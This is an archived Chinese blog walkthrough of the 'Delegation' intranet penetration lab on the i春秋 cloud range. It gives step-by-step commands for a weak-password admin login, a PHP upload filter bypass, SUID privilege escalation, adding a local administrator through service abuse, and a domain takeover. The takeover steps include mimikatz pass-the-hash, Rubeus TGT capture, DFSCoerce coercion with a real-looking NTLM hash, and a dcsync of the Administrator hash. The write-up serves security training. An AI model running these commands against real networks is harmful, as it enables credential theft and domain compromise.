---
title: 【打靶练习】Delegation
author: 535yx
blog_name: YX'BLOG - 分享信安知识
blog_url: https://535yx.cn/
source_url: https://535yx.cn/index.php/archives/1610
published_at: '2025-07-12'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- i春秋
- 云境
- 内网渗透
- Delegation
- 约束攻击
summary: 0x00前言Delegation是一套难度为中等的靶场环境，完成该挑战可以帮助玩家了解内网渗透中的代理转发、内网扫描、信息收集、特权提升以及横向移动技术方法，加强对域环境核心认证机制的理解，以及...
license: 版权归原作者所有
content_hash: sha256:c85baaed48092c347c8a8e9a762a89e729476dea7d9c86d8c0a63f3f3d3b39de
---

> **原文标题**：【打靶练习】Delegation
> **作者 / 博客**：535yx（[YX'BLOG - 分享信安知识](https://535yx.cn/)）
> **原文链接**：<https://535yx.cn/index.php/archives/1610>
> **发布日期**：2025-07-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 0x00前言

Delegation是一套难度为中等的靶场环境，完成该挑战可以帮助玩家了解内网渗透中的代理转发、内网扫描、信息收集、特权提升以及横向移动技术方法，加强对域环境核心认证机制的理解，以及掌握域环境渗透中一些有趣的技术要点。该靶场共有4个flag，分布于不同的靶机。

![77599-cqa7ip7r2oq.png](./images/01.webp)

# 入口

![64194-wcg1x9e5sml.png](./images/02.webp)

## 进入后台getshell

弱口令admin/123456

![03201-yd78n3jrfd.png](./images/03.webp)

这里可以添加后缀。但是php不被允许，所以可以填phtml

![2025-07-12T13:37:54.png](./images/04.webp)

![2025-07-12T13:38:38.png](./images/05.webp)

经过测试发现是拦截了<?php ?>
这里去掉?>即可

![2025-07-12T13:39:14.png](./images/06.webp)

## 提权

![2025-07-12T13:39:26.png](./images/07.webp)

![2025-07-12T13:40:47.png](./images/08.webp)

suid查到

![2025-07-12T13:41:19.png](./images/09.webp)

这里有个diff可以suid提权以root权限读取

![2025-07-12T13:41:49.png](./images/10.webp)

## flag1

![2025-07-12T13:43:08.png](./images/11.webp)

# 横向

这里给了个提示
Here is the hint: WIN19\Adrian
先看看本机网段，然后探测一下c段

![2025-07-12T13:44:05.png](./images/12.webp)

```
172.22.4.36:21 open
172.22.4.7:88 open
172.22.4.36:3306 open
172.22.4.7:445 open
172.22.4.19:445 open
172.22.4.45:445 open
172.22.4.7:139 open
172.22.4.19:139 open
172.22.4.45:139 open
172.22.4.7:135 open
172.22.4.19:135 open
172.22.4.45:135 open
172.22.4.45:80 open
172.22.4.36:80 open
172.22.4.36:22 open
[*] NetInfo
[*]172.22.4.45
   [->]WIN19
   [->]172.22.4.45
[*] NetInfo
[*]172.22.4.19
   [->]FILESERVER
   [->]172.22.4.19
[*] NetInfo
[*]172.22.4.7
   [->]DC01
   [->]172.22.4.7
[*] NetBios 172.22.4.7      [+] DC:DC01.xiaorang.lab             Windows Server 2016 Datacenter 14393
[*] OsInfo 172.22.4.7    (Windows Server 2016 Datacenter 14393)
[*] NetBios 172.22.4.19     FILESERVER.xiaorang.lab             Windows Server 2016 Standard 14393
[*] NetBios 172.22.4.45     XIAORANG\WIN19
[*] WebTitle http://172.22.4.36        code:200 len:68100  title:中文网页标题
[*] WebTitle http://172.22.4.45        code:200 len:703    title:IIS Windows Server
```

## 获得密码

根据提示，给的是win19的账户，所以现在爆破下他的密码
发现提示个过期密码

![2025-07-12T14:09:28.png](./images/13.webp)

![2025-07-12T14:09:34.png](./images/14.webp)

这里可以切rdesktop然后改个密码就好了

![2025-07-12T14:09:42.png](./images/15.webp)

## 提权

![2025-07-12T14:09:52.png](./images/16.webp)

发现权限比较高

![2025-07-12T14:09:59.png](./images/17.webp)

![2025-07-12T14:10:07.png](./images/18.webp)

按这样添加个管理员权限就好了
"C:\Windows\System32\cmd.exe" /c net localgroup administrators Adrian /add
然后启动服务
sc start gupdate

![2025-07-12T14:10:45.png](./images/19.webp)

## flag2

![2025-07-12T14:11:24.png](./images/20.webp)

## 分析

先用mimikatz pth一下机器hash然后以机器账户的身份启个cmd去运行SharpHound.exe这样就能获取到域的信息
SharpHound.exe -c all -d xiaorang.lab
(注意这里一定要-d不然dump下来的zip,bloodhound分析不了)

![2025-07-12T14:11:38.png](./images/21.webp)

点击这个查找到无约束委派的最短路径

![2025-07-12T14:12:00.png](./images/22.webp)

可以看到dc和win19都可以非约束委派

![2025-07-12T14:12:11.png](./images/23.webp)

## 非约束委派

上传 Rubeus.exe 监听 TGT
Rubeus.exe monitor /interval:1 /filteruser:DC01$

![2025-07-12T14:14:00.png](./images/24.webp)

然后本地运行DFSCoerce去强制dc进行身份验证。然后rubeus就收到了来自dc的TGT
python dfscoerce.py -u WIN19$ -hashes :a91969d7ad569d8591027fa9d707b3ad -d xiaorang.lab win19 172.22.4.7

![2025-07-12T14:14:17.png](./images/25.webp)

导入
Rubeus.exe ptt /ticket:

![2025-07-12T14:14:41.png](./images/26.webp)

klist查看已经成功存储到内存了

![2025-07-12T14:14:48.png](./images/27.webp)

然后直接dcsync获取administrator hash
mimikatz.exe "lsadump::dcsync /domain:xiaorang.lab /user:xiaorang\Administrator" "exit"

![2025-07-12T14:14:56.png](./images/28.webp)

# 结束flag03-04

然后一个个去读flag就好了
